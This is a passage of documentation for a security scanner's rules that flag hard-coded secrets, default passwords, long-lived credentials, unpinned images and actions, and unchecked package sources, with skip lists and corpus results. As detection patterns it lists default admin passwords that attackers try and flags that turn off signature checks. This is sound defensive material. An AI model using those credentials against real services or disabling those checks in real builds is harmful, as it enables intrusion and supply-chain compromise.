- 2 are Emissary's Datadog manifests, which commit a Datadog API key.
- 1 is Jenkins X's WhiteSource settings, which commit two tokens.
- 1 is Loki's production Compose file, which sets `MINIO_ROOT_PASSWORD`.

## Infrastructure Code Passwords

### `rules.iacHardcodedPassword.enabled`

The `iac-hardcoded-password` rule reports one high-risk finding per file for passwords, tokens, and keys written into infrastructure code. The value is committed to the repository, and every environment built from the code shares it. The finding names the settings and lines, never the values.

| Format | Read |
| --- | --- |
| Terraform and Terragrunt | Attributes such as `password`, `master_password`, `administrator_login_password`, `admin_password`, or `auth_token` set to a string, in resources, providers, modules, `locals`, `inputs`, and `.tfvars` files, and the `default` of a variable named like a secret |
| CloudFormation | Properties such as `MasterUserPassword` set to a string, and the `Default` of a parameter named like a secret, in YAML and JSON templates |
| Ansible | Variables named like a secret in `group_vars`, `host_vars`, and inventories, including `ansible_password` and `ansible_become_pass` on INI host lines |

A setting is a secret when its name ends with a word such as `password`, `secret`, `token`, `api_key`, `access_key`, or `private_key`, as in `credential-file`. The values are read before redaction, which would hide them, and files matched by `ignorePaths` are checked too.

These are not reported:

- Variables, references, and generated values, such as `var.db_password`, `${random_password.db.result}`, `!Ref DBPassword`, `{{resolve:secretsmanager:...}}`, Ansible's `!vault` and `{{ vault_* }}`, and ARNs.
- Variables that say where a secret is kept, such as `ssm_key_password` or a description that names a path, parameter, or secret name.
- The same placeholders, local defaults, test values, paths, switches, and numbers that `deployment-env-secret` skips, and time units such as `minutes`.
- Inline code in CloudFormation block scalars, YAML that is not a CloudFormation template, and Ansible role defaults.
- Documentation, CI pipelines, Molecule scenarios, files whose path names development, local, test, CI, example, sample, demo, proof-of-concept, or design files, quick starts and playgrounds, end-to-end and integration test setups, test files matched by `rules.missingTests.testGlobs`, and fixture directories.

On about 144,800 files from the earlier corpora and 39 Terraform and CloudFormation projects, the rule reports 1. The corpus includes about 17,100 Terraform files from terraform-aws-modules, Cloud Posse, Azure, Google, and HashiCorp's providers, about 1,070 CloudFormation templates, and 366 Ansible inventory and variable files. The one report is a VMware inventory script's sample settings, which set `password=vmware`. These projects take their passwords from variables, so the cases the rule reports are covered by its unit tests.

## Application Config Passwords

### `rules.appConfigSecret.enabled`

The `app-config-secret` rule reports one high-risk finding per file for passwords, tokens, and keys written into an application's configuration. The value is committed to the repository, and every environment that reads the file shares it. The finding names the settings and lines, never the values.

| Framework | Read |
| --- | --- |
| Spring Boot | Settings named like a secret, such as `spring.datasource.password` or `app.stripe.api-key`, in `application*.properties`, `application*.yml`, and `bootstrap*.yml`, and `password=` in JDBC URLs |
| ASP.NET | `"Password"`, `"ApiKey"`, and similar settings in `appsettings*.json`, `Password=` and `Pwd=` in connection strings, and `<add key="..." value="...">` and `connectionString` in `web.config` and `app.config` |
| Django | `"PASSWORD": "..."` in `DATABASES`, settings such as `EMAIL_HOST_PASSWORD = "..."`, and literal defaults such as `os.environ.get("DB_PASSWORD", "...")`, in settings modules |
| Rails | `password:` in `config/database.yml` sections other than development and test |
| Laravel | `'password' => '...'` and literal defaults such as `env('DB_PASSWORD', '...')` in `config/*.php` |
| node-config | Settings named like a secret in `config/default.json`, `config/production.json`, and `config/staging.json` |

A setting is a secret when its name, or the last part of a dotted name, ends with a word such as `password`, `secret`, `token`, `api-key`, or `private-key`, as in `credential-file`. The values are read before redaction, which would hide them, and files matched by `ignorePaths` are checked too.

These are not reported:

- Values filled in from the environment, such as `${DB_PASSWORD}`, `os.environ["DB_PASSWORD"]`, `<%= ENV["DATABASE_PASSWORD"] %>`, or `env('DB_PASSWORD')` with an empty default, and encrypted values such as Jasypt's `ENC(...)` and Spring Cloud Config's `{cipher}`.
- Connection strings without a password, such as `Trusted_Connection=True`.
- The same placeholders, local defaults, test values, paths, switches, and numbers that `deployment-env-secret` skips.
- Django's and Rails' `SECRET_KEY` and `secret_key_base`, which `hardcoded-session-secret` reads, and node-config's `custom-environment-variables.json`, whose values name variables.
- Development and test settings, such as `application-dev.properties` and `database.yml`'s `development:` and `test:` sections, documentation, CI pipelines, examples, quick starts, test files matched by `rules.missingTests.testGlobs`, and fixture directories.

On about 2,520 application config files from 53 Spring Boot, ASP.NET, Django, Rails, and Laravel apps and the earlier corpora, the rule reports 52 files. Each one commits a credential:
- 17 are Spring Boot tutorials that set database passwords, from SpringBoot-Learning and mall-learning.
- 28 are deployable Spring Boot apps with default database, Redis, MinIO, and JWT secrets, or committed private keys: Apache HertzBeat, InLong, ShenYu, and DolphinScheduler, litemall, mall, jeecg-boot, eladmin, xxl-job, and Nacos.
- 4 are ASP.NET connection strings and tokens, from eShopOnWeb, eShop, and run-aspnetcore-microservices.
- 3 are Django and Laravel settings: djangoproject.com's Akismet key, Taiga's database password, and Monica's literal `env()` default.

Earlier passes also matched empty values followed by a comment, Python module paths, instructions written in Chinese, and values that repeat their key, such as `token: "token"`. These are skipped now.

## CI Pipeline Secrets

### `rules.ciConfigSecret.enabled`

The `ci-config-secret` rule reports one high-risk finding per file for tokens, passwords, and keys written into a CI pipeline instead of read from the CI's secrets. The value is committed to the repository, and because the CI does not know it is a secret, it cannot mask it in job logs. The finding names the variables and lines, never the values.

| CI | Read |
| --- | --- |
| GitHub Actions | `env:` maps and action inputs under `with:`, such as `api-key: ...`, in `.github/workflows` |
| GitLab CI | `variables:` maps, including `NAME:` with `value:` below it, in `.gitlab-ci.yml` and included files under `.gitlab-ci/` and `.gitlab/ci/` |
| CircleCI, Drone, Woodpecker, Buildkite, AppVeyor | `environment:` and `env:` maps |
| Azure Pipelines | `variables:` maps and `- name:` with `value:` lists |
| Travis CI | `env:` and `global:` lists of `NAME=value` |
| Jenkins | `NAME = '...'` in a `Jenkinsfile`'s `environment { }` block |

A variable is a secret when its name ends with a word such as `TOKEN`, `PASSWORD`, `SECRET`, `API_KEY`, or `ACCESS_KEY`, as in `credential-file`. The values are read before redaction, which would hide them, and files matched by `ignorePaths` are checked too.

These are not reported:

- Values read from the CI's secrets and variables, such as `${{ secrets.NAME }}`, `$CI_REGISTRY_PASSWORD`, `$(NugetApiKey)`, Jenkins' `credentials('id')`, and Drone's `from_secret`.
- Names of secrets kept elsewhere, such as `image-pull-secret: registry`, Jenkins credential IDs such as `JOB_CREDENTIALS = 'gcs-plugin'`, and FOSSA's push-only API keys, which FOSSA documents as safe to publish in CI files.
- Service containers' settings, and the passwords of database and broker images that jobs start for their tests, such as `POSTGRES_PASSWORD` and `MYSQL_ROOT_PASSWORD`.
- The same placeholders, local defaults, and test values that `deployment-env-secret` skips, including `minioadmin` and `s3cr3t`, and secrets passed on a command line, which this rule does not read.
- Example, sample, demo, and fixture pipelines, documentation, test files matched by `rules.missingTests.testGlobs`, and fixture directories.

On about 3,280 CI files from the earlier corpora, including about 3,100 GitHub Actions workflows, 70 Jenkinsfiles, and 53 Travis files, the rule reports 5. Each one commits a value: MinIO's Go client's KMS test key in two workflows, django-debug-toolbar's test database password, a Kubeflow Pipelines access key, and KubeEdge's FOSSA key, set under a generic `api-key` input. Earlier passes also matched these, which are skipped now:
- Drone's `from_secret`.
- Cilium's `image-pull-secret` names.
- Jenkins credential IDs in Beats.
- FOSSA keys in Flux, Dapr, Jaeger, Weave GitOps, and Flagger.
- MinIO's and Swift's test defaults.

## ConfigMap Secrets

### `rules.configMapSecret.enabled`

The `configmap-secret` rule reports one high-risk finding per file for passwords, tokens, and keys written into Kubernetes ConfigMaps. The values are committed to the repository, and in the cluster a ConfigMap is not treated as secret: the built-in `view` role, and many operators and dashboards, can read every ConfigMap in a namespace but no Secrets, and encryption at rest is usually set up for Secrets only. The finding names the keys and lines, never the values.

| Form | Read |
| --- | --- |
| A key named like a secret | `DB_PASSWORD: ...`, `api_key: ...`, and similar keys in a ConfigMap's `data` |
| A config file kept in the ConfigMap | Settings in block values such as `application.properties: \|`, `config.yaml: \|`, `settings.json: \|`, or `app.env: \|`, such as `spring.datasource.password=...`, `password: ...`, `"apiKey": "..."`, or `export API_TOKEN=...` |
| Kustomize | `literals` of a `configMapGenerator` in `kustomization.yaml`, such as `- SMTP_PASSWORD=...` |

A key or setting is a secret when its name ends with a word such as `PASSWORD`, `TOKEN`, `SECRET`, `API_KEY`, or `ACCESS_KEY`, as in `deployment-env-secret`, and a dotted setting is judged by its last part. Base64 values are also read decoded, so an encoded sample value is skipped like a plain one. The values are read before redaction, which would hide them, and files matched by `ignorePaths` are checked too. `kubernetes-secret-values` reads Secrets.

These are not reported:

- Values filled in at deploy time, such as `{{ .Values.db.password }}`, `${API_TOKEN}`, and `$(SECRET)`, and the same placeholders, local defaults, and test values that `deployment-env-secret` skips.
- Names of Secrets and of keys in them, such as `credentialsSecret: jaeger-creds`, `existingSecret: orders-db`, or `secretKey=signing-secret`.
- Settings that are not credentials, such as `DB_USER`, `TOKEN_URL`, or `PASSWORD_MIN_LENGTH`, URLs, which `url-credentials` reads, comments, and lines outside the change.
- CI, end-to-end, and integration setups, quick starts, playgrounds, `hack` and `docs` folders, documentation, files whose path names development, local, test, example, sample, or demo manifests, test files matched by `rules.missingTests.testGlobs`, and fixture directories.

On about 3,090 ConfigMap manifests and Kustomize files, about 2,520 from the earlier corpora and 575 from Helm charts and sample apps such as Bitnami's and Grafana's charts, Kubernetes Goat, the Online Boutique, Sock Shop, Robot Shop, the OpenTelemetry demo, kube-prometheus, the Zalando Postgres operator, and Apache Linkis, APISIX, and SkyWalking, the rule reports one file: the Apache Linkis 1.8.0 Helm chart's ConfigMap, which sets the gateway admin password in `linkis-mg-gateway.properties`. Earlier passes also matched Tekton's `credentialsSecret: "jaeger-creds"` and Kubeflow Pipelines' `secretKey=signing-secret`, which name a Secret and a key in it, and Argo Workflows' Dex client secret, which is `example-app-secret` in base64. These are skipped now.

## Terraform Sensitive Values

### `rules.terraformSensitiveValue.enabled`

The `terraform-sensitive-value` rule warns, once per file, about Terraform secrets left visible in `plan` and `apply` output. Terraform hides a value in its output only when the provider marks the setting as sensitive, as the AWS provider does for an RDS instance's `password`, or when the value comes from something marked sensitive. A password in a variable without `sensitive = true` is printed in full wherever it goes into another setting, such as an instance's `user_data`, a container definition, a Helm `set` value, or a Kubernetes ConfigMap, and the output of `plan` usually ends up in CI logs and pull request comments. The rule reads:

- `variable` blocks whose name ends in a secret, such as `db_password`, `github_token`, `oidc_client_secret`, `ssh_private_key`, `slack_webhook_url`, or `UPCLOUD_PASSWORD`, without `sensitive = true` or `ephemeral = true`.
- `nonsensitive()` around a value named for a secret, such as `nonsensitive(local.webhook_github_secret)` in a Helm value or `nonsensitive(random_password.admin.result)` in an output, which removes Terraform's redaction.

These are not reported:

- Variables marked `sensitive` or `ephemeral`, and variables with secret words that are not secrets: names that do not end in one, such as `password_length`, `secret_name`, or `ssh_public_key`, `bool`, `number`, and object types, `true`, `false`, and number defaults, and descriptions that say the value is the name, ARN, ID, or path of a secret.
- `nonsensitive()` used to compare a secret, such as `nonsensitive(var.client_secret) == ""`, around a map's keys, a length, or a hash, and around values that are not named for secrets, such as an AMI ID read from SSM.
- `.tfvars` files, where `iac-hardcoded-password` reads written values, and test, example, sample, demo, and Enos setups.

On about 4,650 Terraform files from the earlier corpora, outside tests and examples, 150 variables are named for secrets and 41 of them are marked. The rule reports 61 files in 14 repositories: Cloud Posse's components, which also pass a GitHub deploy key and webhook secret to Argo CD's Helm chart through `nonsensitive()`, Google's Cloud SQL modules, DFDS's, GOV.UK's, cloud.gov's, and the Ministry of Justice's infrastructure, the Atlantis module, Kubespray, Lokomotive, Apache DolphinScheduler, and Azure's compute module. Some of these variables reach only settings the provider hides, such as a database's `password`; others would be printed, such as a support token written into instance user data through a `null_resource` trigger.

## Secret Keys in the Browser

### `rules.browserSecretKey.enabled`

The `browser-secret-key` rule reports, once per file, API clients allowed to run in the browser with a secret key the build puts in the page. The SDKs that Stainless generates, among them OpenAI's, Anthropic's, Groq's, Together's, and Cerebras's, refuse to start in a browser unless `dangerouslyAllowBrowser: true` is set, because their key would then be in the JavaScript every visitor downloads. Anyone can copy it from the bundle or the network tab and spend on the account, read its stored files and conversations, or use up its quota. The rule reads the client's options around that switch, and follows `apiKey` to a variable set in the same file:

| Key | Severity |
| --- | --- |
| A variable that the framework puts in browser code, such as `import.meta.env.VITE_OPENAI_API_KEY`, `process.env.NEXT_PUBLIC_...`, `REACT_APP_`, `EXPO_PUBLIC_`, `VUE_APP_`, `NUXT_PUBLIC_`, `GATSBY_`, or `PUBLIC_` | High |
| A key written in the code | High |
| Another environment variable, such as `process.env.OPENAI_API_KEY`, which reaches the browser only if the bundler inlines it | Warning |

These are not reported:

- Keys each user supplies, from settings, storage, component state, or a parameter, as in apps where users bring their own key, and placeholders such as `'your-api-key-here'`.
- Server code, such as Next.js API routes and route handlers, SvelteKit server files, Supabase and Netlify functions, workers, and scripts, where the switch only silences the SDK's check in edge runtimes.
- The switch turned off, the SDKs' own definitions and type files, comments, tests, examples, demos, and Storybook.

Code search finds about 17,000 files that set the switch. On 4,072 of them, taken from GitHub's code search across TypeScript, TSX, JavaScript, JSX, Vue, Svelte, and ES module files, 3,860 turn it on, and the rule reports 1,747 files in 1,532 repositories: 1,342 give the client a public build variable, 209 a key written in the code, 41 both, and 155 another environment variable. Most use OpenAI's SDK, then Groq's and Anthropic's. Of the files not reported, 917 take a key the user or app supplies, 502 pass a variable set in another file, 277 give no `apiKey`, 208 are server code, and 194 are tests and examples.

## Long-Lived Cloud Keys

### `rules.longLivedCloudKey.enabled`

The `long-lived-cloud-key` rule warns, once per file, about infrastructure code that creates cloud credentials that stay valid for months or years: AWS access keys and Google Cloud service account keys until someone revokes them, and Azure application secrets until their end date, two years by default. The secret is kept in the deployment's state, such as Terraform's state file in plain text, and is usually copied from there into CI settings, other tools, and laptops, so a leak can go unnoticed for as long as the key lives. Roles, OIDC federation, workload identity, and managed identities give the same access with credentials that expire within the hour. The rule reads:

| Cloud | Resources |
| --- | --- |
| AWS | Terraform's `aws_iam_access_key`, CloudFormation's `AWS::IAM::AccessKey`, the CDK's `iam.AccessKey` and `CfnAccessKey`, and Pulumi's `aws.iam.AccessKey` |
| Google Cloud | Terraform's `google_service_account_key` and Pulumi's `gcp.serviceaccount.Key` |
| Azure | Terraform's `azuread_application_password` and `azuread_service_principal_password`, and Pulumi's `azuread.ApplicationPassword` and `ServicePrincipalPassword` |

These are not reported:

- References to existing keys, such as `data "aws_iam_access_keys"` or `azuread_application_password.ci.value`, OIDC providers, workload identity pools, and comments.
- Examples, tests, and documentation.

On 4,246 files from GitHub's code search that name these resources, the rule reports 2,723 in 2,233 repositories: 1,263 create Azure application secrets, 784 AWS access keys, and 677 Google Cloud service account keys. In the earlier Terraform corpora, it reports keys in 12 projects, among them the terraform-aws-modules IAM module and Google's GKE module. The files not reported only refer to keys, or are tests and examples.

## Long-Lived Service Account Tokens

### `rules.longLivedServiceAccountToken.enabled`

The `long-lived-service-account-token` rule warns, once per file, about Kubernetes service account tokens that do not expire. Since Kubernetes 1.24, pods get tokens from the TokenRequest API that expire and stop working when the pod is deleted. A Secret of type `kubernetes.io/service-account-token` still makes Kubernetes fill in an old-style token that never expires, kept in the Secret until someone deletes it. Anyone who can read Secrets in the namespace, or finds a copy in a CI setting, kubeconfig, or log, can act as the service account for as long as the Secret exists. These tokens are usually made for CI systems and dashboards, whose service accounts often have wide roles. The rule reads:

| Form | Example |
| --- | --- |
| Manifests and Helm templates | A `kind: Secret` document with `type: kubernetes.io/service-account-token`, also in an OpenShift template's objects or a manifest a script writes |
| Terraform | `kubernetes_secret` and `kubernetes_secret_v1` with `type = "kubernetes.io/service-account-token"` |
| Scripts | `kubectl create secret generic --type=kubernetes.io/service-account-token`, and `kubectl create token` with a `--duration` longer than a week, such as `8760h` |
| Client code | Pulumi and Python `type: "kubernetes.io/service-account-token"`, Go `Type: corev1.SecretTypeServiceAccountToken`, and fabric8's `withType(...)` |

The finding is high when the same file binds a service account to `cluster-admin`, since the token may then control the whole cluster.

These are not reported:

- Lookups of existing token Secrets, such as `--field-selector type=kubernetes.io/service-account-token` and `secret.Type == corev1.SecretTypeServiceAccountToken`, and policies, such as Kyverno's, that match the type to block it.
- `kubectl create token` without `--duration`, which gives an hour, or with a week or less.
- Listings of existing Secrets, such as mock data for a dashboard, log lines, and `kubectl describe` output.
- Security scanners and their checks, which name the type to find it, and capture-the-flag and benchmark labs.
- Comments, examples, tests, documentation, and local clusters such as kind and minikube.

On 5,145 files from GitHub's code search, in 3,551 repositories, that name the token Secret type, Go's `SecretTypeServiceAccountToken`, or `kubectl create token`, the rule reports 1,898 in 1,474 repositories: 593 Terraform files, 505 manifests and Helm templates, 419 scripts, and 381 files of code, such as kubeconfig generators and operators. 347 are high, 91 of them admin users for the Kubernetes Dashboard. 51 files ask `kubectl create token` for 30 days or more, most often one or ten years. The files not reported look token Secrets up or list them, are tests, examples, and documentation, or name the type in another language's files, such as Markdown.

## Long-Lived Signed URLs

### `rules.longLivedSignedUrl.enabled`

The `long-lived-signed-url` rule warns, once per file, about signed URLs that stay valid for more than a day. A signed URL carries its own permission: anyone who gets the link, from a log, a browser history, a forwarded email, a chat, or a referrer header, can download or upload with it without logging in until it expires. A shared access signature that Azure signs with the storage account key can only be revoked by rotating that key. The rule reads the duration near the signing call:

| Service | Signing calls | Durations |
| --- | --- | --- |
| Amazon S3 | boto3's `generate_presigned_url` and `generate_presigned_post`, the JavaScript SDK's `getSignedUrl` and `createPresignedPost`, Go's `PresignedGetObject` and `PresignGetObject`, Java's `presignGetObject`, Ruby's `presigned_url`, and `aws s3 presign` | `ExpiresIn=604800`, `expiresIn: 60 * 60 * 24 * 7`, `Expires: 172800`, `expires_in:`, `--expires-in`, `7*24*time.Hour`, `Duration.ofDays(7)` |
| Google Cloud Storage | `generate_signed_url` and `generateSignedUrl` | `expiration=timedelta(days=7)` |
| Azure Storage | `generate_blob_sas` and the other `generate_*_sas` functions, `generateBlobSASQueryParameters`, `GenerateSasUri`, and `BlobSasBuilder` | `expiry=datetime.utcnow() + timedelta(days=365)`, `AddDays(30)`, `AddYears(2)` |

The finding is high when the link lasts more than a week, which S3 does not allow but Google Cloud's older signatures and Azure do, and a warning otherwise.

These are not reported:

- Links of a day or less.
- Long durations more than ten lines above or six lines below a signing call, such as cache and session lifetimes.
- Durations the rule cannot read, such as variables, and comments, packages committed inside virtualenvs and `vendor` folders, examples, tests, and documentation.

On 6,063 files from GitHub's code search, in 5,119 repositories, that sign URLs with a long duration, the rule reports 1,147 in 962 repositories: 734 for S3, 278 for Google Cloud Storage, and 135 for Azure. 894 sign links for 7 days, the most S3 allows, and 139 for a year or more, up to centuries. 195 are high. The files not reported sign links for a day or less, set the duration from a variable or more than ten lines from the call, or are packages committed inside virtualenvs, examples, and tests.

## Default Passwords

### `rules.defaultCredentials.enabled`

The `default-credentials` rule flags, once per file, services deployed with the default password their image, chart, or documentation ships with. The secret rules skip such values on purpose, since they are not secrets anyone made, but they are the first passwords scanners and attackers try: whoever reaches the service logs in as its administrator. The official RabbitMQ image, for one, lets the `guest` account log in from the network. The rule reads these settings, as `NAME=value`, `NAME: value`, Kubernetes `env` entries, ECS and Terraform `{ name, value }` pairs, and Helm values:

| Service | Settings | Default values |
| --- | --- | --- |
| Grafana | `GF_SECURITY_ADMIN_PASSWORD`, `admin_password`, and the chart's `adminPassword` | `admin`, `grafana`, `prom-operator` |
| MinIO | `MINIO_ROOT_PASSWORD`, `MINIO_SECRET_KEY`, and the chart's `rootPassword` | `minioadmin`, `minio123` |
| RabbitMQ | `RABBITMQ_DEFAULT_PASS`, `default_pass` | `guest` |
| Keycloak | `KEYCLOAK_ADMIN_PASSWORD`, `KC_BOOTSTRAP_ADMIN_PASSWORD` | `admin`, `keycloak` |
| pgAdmin | `PGADMIN_DEFAULT_PASSWORD` | `admin`, `pgadmin` |
| Airflow and Superset | `_AIRFLOW_WWW_USER_PASSWORD`, `SUPERSET_ADMIN_PASSWORD` | `airflow`, `admin` |
| Elasticsearch and Neo4j | `ELASTIC_PASSWORD`, `NEO4J_AUTH` | `changeme`, `neo4j/neo4j`, `neo4j/password` |
| Postgres, MySQL, MariaDB, and MongoDB | `POSTGRES_PASSWORD`, `MYSQL_ROOT_PASSWORD`, `MARIADB_ROOT_PASSWORD`, `MONGO_INITDB_ROOT_PASSWORD`, and their charts' settings | `postgres`, `root`, `mysql`, `example`, `password` |

Each service also counts `password` and its own name as defaults. The finding is high for the admin consoles and a warning for databases, which are more often kept on an internal network. Short Helm names, such as `adminPassword` or `rootPassword`, count only in a file about that chart.

These are not reported:

- Variables and secret references, such as `${GRAFANA_PASSWORD}` and `secretKeyRef`, and any other value.
- Compose files and bare `.env` files outside a deployment path, since they are most often a developer's local stack. A Compose file counts when its path names `prod`, `production`, `deploy`, `infra`, `ops`, `stack`, `swarm`, `release`, `live`, `hosting`, or `server`. Compose files with other names, such as `keycloak.yml`, are known by a top-level `services:` without a `kind:`.
- Development and local setups, such as `docker-compose.dev.yml`, Compose overrides, JHipster's `src/main/docker`, and `local`, `sandbox`, and `playground` folders, environment templates such as `.env.example` and `.env.production.template`, CI pipelines and service containers, and labs and workshops.
- Comments, examples, tests, and documentation.

On 7,734 files from GitHub's code search, in 7,309 repositories, that set these defaults, the rule reports 334 in 328 repositories, nearly all high: Grafana in 86, Keycloak in 78, MinIO in 74, RabbitMQ in 72, Postgres in 68, pgAdmin in 21, MySQL and MariaDB in 19, and Neo4j in 12. They are Compose files under `deploy`, `infra`, and production paths, production `.env` files, Kubernetes manifests, and Terraform. Most of the files not reported are a repository's root `docker-compose.yml` or `.env`, which this rule treats as a developer's local stack, and JHipster's `src/main/docker` files, CI pipelines, and examples.

## Unpinned Actions

### `rules.unpinnedActions.allowedOwners`

The `unpinned-action` rule warns about added `uses:` lines in `.github/workflows/*.yml` and `action.yml` files that point to a tag or branch, such as `tj-actions/changed-files@v45` or `acme/shared-workflows/.github/workflows/deploy.yml@main`, and about `docker://` images without an `@sha256:` digest. A tag or branch can be moved to other code after the pull request is reviewed, which is how the `tj-actions/changed-files` compromise in March 2025 reached thousands of repositories. A full 40-character commit SHA cannot be moved.

Local actions (`./...`) are not reported. Actions whose owner is listed in `allowedOwners` are not reported either; the default lists GitHub's own `actions` and `github` organizations. Add the organizations you trust to keep releases in place, compared without case:

```yaml
rules:
  unpinnedActions:
    allowedOwners:
      - "actions"
      - "github"
      - "acme"
```

Comment lines are skipped. Like `workflow-risk`, the rule also checks workflow files matched by `ignorePaths`. `rules.unpinnedActions.enabled: false` turns it off.

## Subresource Integrity

### `rules.subresourceIntegrity.enabled`

The `subresource-integrity` rule warns, once per file, about scripts and stylesheets loaded from public CDNs without an `integrity` hash. Without the hash, the browser runs whatever the CDN serves, so a compromised package, publisher account, or CDN reaches every page that loads it, with access to the visitor's session and to what they type. With the hash, the browser refuses a file that does not match, so a pinned version cannot be changed under the page.

The rule reads `<script src>` tags, `<link rel="stylesheet">` and `<link rel="modulepreload">` tags, on one line or across several, in HTML pages and templates (ERB, EJS, Handlebars, Jinja, Twig, Blade and PHP, Razor, JSP, Liquid, Go templates), components (JSX, TSX, Vue, Svelte, Astro), and HTML written into strings in JavaScript, TypeScript, Python, Ruby, Go, Java, Kotlin, and C#, such as a GraphQL or API documentation page. It reports the tag when its URL is on one of these public CDNs:

- cdnjs (`cdnjs.cloudflare.com`), jsDelivr (`cdn.jsdelivr.net`), unpkg (`unpkg.com`), esm.sh, Skypack, and JSPM
- `code.jquery.com`, BootstrapCDN, Google Hosted Libraries (`ajax.googleapis.com`), the Microsoft Ajax CDN, and the DataTables CDN
- BootCDN, Staticfile, and Baomitu, RawGit and githack, Statically, and the Ionic, Plotly, D3, CKEditor, and Font Awesome release CDNs

These are not reported:

- Tags with an `integrity` attribute, including Vue's `:integrity` and JSX's `integrity={...}`.
- Files served from your own site, and scripts that cannot carry a hash because their provider changes them in place, such as Google Analytics, Google Tag Manager, Stripe.js, and Google Fonts' stylesheets.
- Links that load nothing into the page, such as `preconnect` and icons.
- Comment lines, Markdown and other documentation, TypeScript declaration files, minified files, source maps, files whose path names development, local, test, CI, example, sample, or demo code, test files matched by `rules.missingTests.testGlobs`, and fixture directories.

On about 62,000 files of libraries that serve their own pages, such as Swagger UI and ReDoc wrappers, GraphiQL and GraphQL playgrounds, admin themes, documentation themes, and report generators, and the apps in the other corpora, the rule reports 25 files, each a CDN tag without a hash. Among them are GraphQL Yoga's, Ariadne's, and Strawberry's GraphQL pages, Django Ninja's Swagger and ReDoc pages, better-auth's API reference, Rails' route visualizer, MkDocs' built-in themes, Docsify's starter page, express-status-monitor, and the Start Bootstrap Agency theme.

## Insecure Package Sources

### `rules.insecurePackageSource.enabled`

The `insecure-package-source` rule reports, once per file, package managers set to skip signature or checksum checks, or to download packages over HTTP or without TLS checks. Anyone on the network path, a hijacked mirror, or a poisoned cache can then swap in a package, and its install scripts run in the build and its code in the app.

| Severity | Package manager | Read |
| --- | --- | --- |
| High | apt | `--allow-unauthenticated`, `--allow-insecure-repositories`, `[trusted=yes]` on a source, `APT::Get::AllowUnauthenticated` and `Acquire::AllowInsecureRepositories` set to true, and Ansible's `allow_unauthenticated: true` |
| High | yum, dnf, rpm, apk | `gpgcheck=0` in `.repo` files and `gpgcheck: no`, `--nogpgcheck`, Ansible's `disable_gpg_check: true`, `rpm --nosignature` and `--nodigest`, and `apk --allow-untrusted` |
| High | Go | `GOSUMDB=off`, `GONOSUMDB=*`, `GONOSUMCHECK=1`, and `-insecure` in `GOFLAGS` |
| Warning | Go | `GOINSECURE` |
| Warning | pip, Pipenv, Poetry, uv | `--trusted-host` and `trusted-host =`, `--index-url`, `--extra-index-url`, and `--find-links` over HTTP, `-i` and `-f` over HTTP in requirements files and pip commands, `index-url =` over HTTP in `pip.conf`, and `url =` over HTTP under `[[source]]`, `[[tool.poetry.source]]`, or `[[tool.uv.index]]` |
| Warning | npm, Yarn | `registry` over HTTP, Yarn's `npmRegistryServer` over HTTP, `enableStrictSsl: false`, and `unsafeHttpWhitelist` |
| Warning | Maven, Gradle | `<url>` over HTTP in a `<repository>`, `<pluginRepository>`, `<snapshotRepository>`, or `<mirror>`, and Gradle's `allowInsecureProtocol` |
| Warning | Docker, containerd | `insecure-registries` in `daemon.json`, `--insecure-registry`, and `skip_verify`, `insecure_skip_verify`, and `plain-http` in containerd's `hosts.toml` |
| Warning | NuGet, Composer, RubyGems, conda | Package sources over HTTP and `allowInsecureConnections="true"` in `nuget.config`, `"secure-http": false` and `"disable-tls": true`, `source "http://..."` in a Gemfile and `gem --source http://...`, and `ssl_verify: false` |

The rule reads Dockerfiles, shell scripts, Makefiles, CI and Ansible YAML, `.repo` and `sources.list` files, and each package manager's own configuration files. npm's `strict-ssl=false` is reported by `disabled-security-check`.

These are not reported: HTTPS sources with checks on; local mirrors on `localhost`, `127.0.0.1`, `::1`, or `host.docker.internal`, such as Verdaccio or devpi; the short flags of other commands, such as `curl -f http://...`; HTTP URLs that are not package sources, such as a project homepage; comment lines; documentation; dev containers, Molecule scenarios, `docker-compose.override.yml`, and files whose path names development, local, test, CI, example, sample, or demo code; test files matched by `rules.missingTests.testGlobs`; and fixture directories.

On about 11,300 Dockerfiles, scripts, YAML files, and package manager configurations from Ansible's collections, Kubernetes agents, and the libraries in the other corpora, the rule reports nine, each a real unchecked source. Seven Ansible roles, from Grafana's collection and community.sops, install RPMs with `disable_gpg_check: true`, oVirt's role installs a certificate RPM with `rpm --nodigest`, and devise_ldap_authenticatable's Gemfile uses `source "http://rubygems.org"`.

## Unpinned Deployment Images

### `rules.unpinnedDeployImage.enabled`

The `unpinned-deploy-image` rule warns, once per file, about deployments that run a container image with no tag or with `latest`. Each restart, rescheduled pod, or new node can then pull a different image, including one pushed from a compromised registry account or a hijacked upstream, nobody can tell which version runs, and a rollback cannot return to the image that ran before. `dockerfile-risk` already reads a Dockerfile's `FROM`; this rule reads what a deployment runs.

| Where | Read |
| --- | --- |
| Kubernetes | `image:` in manifests with Kubernetes' `apiVersion` or `kind`, such as Deployments, StatefulSets, DaemonSets, Jobs, CronJobs, Pods, Knative Services, and Argo Rollouts, and in Helm templates |
| Compose | `image:` in Compose files whose path names production, such as `docker-compose.prod.yml`, `deploy/compose.yaml`, or a Swarm `stack` |
| ECS and Cloud Run | `"image":` in task definitions' `containerDefinitions` and in service definitions |
| Terraform | `image = "..."` in `kubernetes_*`, `docker_container`, `aws_ecs_task_definition`, and `google_cloud_run_*` resources |

An image counts as unpinned with no tag, such as `ghcr.io/acme/api`, `busybox`, or `redis`, or with `latest`, and pinned with any other tag or a digest.

These are not reported:

- Version tags and digests, template and variable references such as `{{ .Values.image.tag }}` or `${API_IMAGE}`, and ko's `ko://` references.
- Images whose tag, digest, registry, or repository is set by a key next to them, as in Helm values.
- Kustomize bases and kubebuilder's `config` folders, whose overlays set the image with `images:`.
- Compose files outside production paths, which set up a developer's machine, and YAML block text, such as a check's remediation text.
- CI workflows, Drone, Tekton, dev containers, Skaffold and Tilt files, kind configs, end-to-end, benchmark, profiling, and proof-of-concept setups, `hack`, `docs`, and `design` folders, and Molecule.
- Comment lines, documentation, files whose path names development, local, test, CI, example, sample, or demo setups, test files matched by `rules.missingTests.testGlobs`, and fixture directories.

On about 55,900 YAML, JSON, and Terraform files, including about 4,700 with images, from Kubernetes agents, operators, service meshes, and operations tools, the rule reports 44 files, all manifests their users apply as they are: kube-bench's Jobs with `aquasec/kube-bench:latest`, Flux's credential sync integrations with `busybox` and the Azure and AWS CLIs, Tempo's compiled manifests with `grafana/tempo:latest`, kops' addon channels, Argo Rollouts' install manifests, Kuma's Grafana install, ingress-nginx's Prometheus and Grafana deployments, and the Strimzi, CSI host path, Inspektor Gadget, and Coroot manifests.

## CI Script Injection

### `rules.ciScriptInjection.enabled`

